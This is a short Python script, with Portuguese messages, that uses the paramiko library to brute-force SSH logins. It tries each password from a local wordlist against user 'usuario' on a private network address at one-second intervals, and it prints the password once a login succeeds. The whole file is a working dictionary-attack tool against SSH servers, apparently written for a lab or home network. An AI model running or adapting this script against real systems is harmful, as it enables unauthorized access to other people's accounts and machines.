import paramiko
import sys
import time


ip = "192.168.15.5"
porta = 22
user_test = "usuario"
arquivo_senhas = r"c:\Users\$USER\Downloads\senhas.txt.txt"


def conectar_ssh(senha_para_testar):
    client = paramiko.SSHClient()
   
    client.set_missing_host_key_policy(paramiko.AutoAddPolicy())
    
    try:
       
        client.connect(hostname=ip, port=porta, username=user_test, password=senha_para_testar, timeout=2)
        client.close()
        return True 
    except:
        
        client.close()
        return False


def main():
    print(f"[*] Iniciando ataque contra {ip}...")
    
    try:
        with open(arquivo_senhas, "r") as f:
            for linha in f:
                
                senha_limpa = linha.strip()
                
                
                time.sleep(1)
                
                if conectar_ssh(senha_limpa):
                    print(f"\n[+] SENHA ENCONTRADA: {senha_limpa}")
                    break
                else:
                    print(f"[-] Falhou: {senha_limpa}")
                    
    except FileNotFoundError:
        print("[!] Erro: Arquivo de senhas não encontrado.")
    except KeyboardInterrupt:
        print("\n[!] Ataque interrompido pelo usuário.")
        sys.exit()

if __name__ == "__main__":
    main()
